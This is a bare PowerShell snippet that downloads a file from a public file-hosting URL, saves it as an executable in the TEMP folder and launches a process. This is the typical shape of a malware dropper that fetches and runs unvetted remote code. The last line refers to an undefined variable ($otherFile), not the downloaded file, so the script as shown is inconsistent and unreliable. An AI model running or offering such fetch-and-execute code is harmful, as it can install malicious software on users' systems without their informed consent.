$url = 'https://files.catbox.moe/8f464o'
$tempFile = Join-Path $env:TEMP '8f464o.exe'
Invoke-WebRequest -Uri $url -OutFile $tempFile
Start-Process -FilePath $otherFile -Wait
